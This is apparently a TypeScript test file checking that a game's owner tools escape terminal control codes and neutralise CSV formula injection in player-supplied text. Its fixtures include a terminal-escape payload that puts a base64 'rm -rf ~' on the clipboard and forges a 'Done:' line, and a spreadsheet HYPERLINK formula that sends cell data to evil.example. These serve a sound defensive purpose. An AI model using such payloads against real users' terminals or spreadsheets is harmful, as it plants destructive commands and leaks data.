// What the owner's tools print of players' text (HOR-9113, the injection audit of 4 Dec): escape codes shown as
// `\uXXXX`, never run by the terminal, and a player's line feed never a line of its own; a CSV cell never a formula.
import { describe, expect, it } from 'vitest';
import { answerShown } from '../tools/online-mod.ts';
import { csvCell, oneLine, printable, printableJson } from '../tools/printable.ts';

/** Anything the terminal acts on: C0 but the line feed and the tab, DEL, C1, and the bidirectional marks. */
const RAW = /[\u0000-\u0008\u000b-\u001f\u007f-\u009f\u200b-\u200f\u2028-\u202e\u2060-\u2069\ufeff]/;
const EVIL = 'Shako\u001b]52;c;cm0gLXJmIH4=\u0007\u001b[1A\u001b[2K\nDone: nothing \u202eto see\u009b31m';

describe('printable and oneLine', () => {
  it('show every escape code, C1 control and bidirectional mark as its \\uXXXX', () => {
    expect(printable('a\u001b[31mb\u0007c\u009bd\u202ee\u200bf')).toBe('a\\u001b[31mb\\u0007c\\u009bd\\u202ee\\u200bf');
    expect(printable(EVIL)).not.toMatch(RAW);
  });

  it("keep the tools' own line feeds and tabs; oneLine shows a value's own too", () => {
    expect(printable('one\n\ttwo')).toBe('one\n\ttwo');
    expect(oneLine('one\ntwo\r\tthree')).toBe('one\\u000atwo\\u000d\\u0009three');
    expect(oneLine(EVIL)).not.toMatch(/[\n\r]/);
    expect(oneLine(42)).toBe('42');
  });

  it('leave honest text as it was: names in Korean, Chinese, accents, D2 items', () => {
    for (const text of ["Harlequin Crest 'Shako'", '할리퀸 크레스트', '哈利昆之冠', 'Árbol — ¿qué?', '+2 to All Skills (100%)']) {
      expect(printable(text)).toBe(text);
      expect(oneLine(text)).toBe(text);
    }
  });

  it('printableJson is JSON still, its C1 controls and bidirectional marks escaped too', () => {
    const text = printableJson({ name: EVIL }, 2);
    expect(text).not.toMatch(RAW);
    expect(JSON.parse(text)).toEqual({ name: EVIL });
  });
});

describe("online-mod's answers (HOR-9113)", () => {
  it("restore-hero: a save's item names and slots, a player's to write, print as one line each with nothing raw", () => {
    const body = {
      applied: false,
      hero: 'sorceress',
      from: { day: '2026-12-03' },
      level: { now: 80, backup: 81 },
      gear: { now: { head: EVIL, [`ring1${EVIL}`]: 'Ring' }, backup: { head: 'Shako' } },
      items: { now: 30, backup: 31, lost: [{ id: `x1${EVIL}`, name: EVIL }], back: [{ id: 'x2', name: 'Shako' }], elsewhere: [{ id: 'x3', name: 'Jewel', where: EVIL }] },
      changed: ['level'],
      others: [EVIL],
      blockers: [{ error: 'run_open', message: 'A run is open.' }],
    };
    const shown = answerShown('restore-hero', 'acct', 200, JSON.stringify(body));
    expect(shown.text).not.toMatch(RAW);
    // A forged "Done:" never starts a line: every line is one the tool wrote.
    const lines = shown.text.split('\n');
    expect(lines[0]).toMatch(/^Dry run \(nothing changed/);
    expect(lines.filter((line) => line.startsWith('Done'))).toEqual([]);
    expect(shown.text).toContain('head: Shako\\u001b]52;c;cm0gLXJmIH4=\\u0007\\u001b[1A\\u001b[2K\\u000aDone: nothing \\u202eto see\\u009b31m -> Shako');
  });

  it("rechain: a refused run's why and refusal (an item's id in it) print as one line with nothing raw", () => {
    const body = { account: 'a', mode: 'softcore', applied: false, places: 1, release: 1, wait: 0, stuck: 0, passes: [{ run: 'rPass', why: 'within honest play', refusal: `an item no run makes (${EVIL}: count)` }], holds: [] };
    const shown = answerShown('rechain', 'a', 200, JSON.stringify(body));
    expect(shown.text).not.toMatch(RAW);
    expect(shown.text.split('\n')).toHaveLength(3);
    expect(shown.text.split('\n').filter((line) => line.startsWith('Done'))).toEqual([]);
  });

  it('any other answer, its JSON, and an error answer, print with nothing raw', () => {
    expect(answerShown('look', 'a', 200, JSON.stringify({ items: [{ name: EVIL }] })).text).not.toMatch(RAW);
    expect(answerShown('look', 'a', 500, `oops ${EVIL}`).text).not.toMatch(RAW);
  });
});

describe('csvCell', () => {
  it('quotes a cell and doubles its quotes', () => {
    expect(csvCell('a "b" c')).toBe('"a ""b"" c"');
  });

  it('opens a cell a spreadsheet would run as a formula with an apostrophe', () => {
    expect(csvCell('=HYPERLINK("https://evil.example/?"&H2,"see")')).toBe('"\'=HYPERLINK(""https://evil.example/?""&H2,""see"")"');
    for (const text of ['+1+1', '-2+3', '@SUM(A1)', '\t=1', '\r=1']) expect(csvCell(text).startsWith(`"'`), text).toBe(true);
  });

  it('leaves a number, negative too, and plain words as they are', () => {
    expect(csvCell('-3')).toBe('"-3"');
    expect(csvCell('+12.5')).toBe('"+12.5"');
    expect(csvCell('More loot in the Pit')).toBe('"More loot in the Pit"');
  });
});
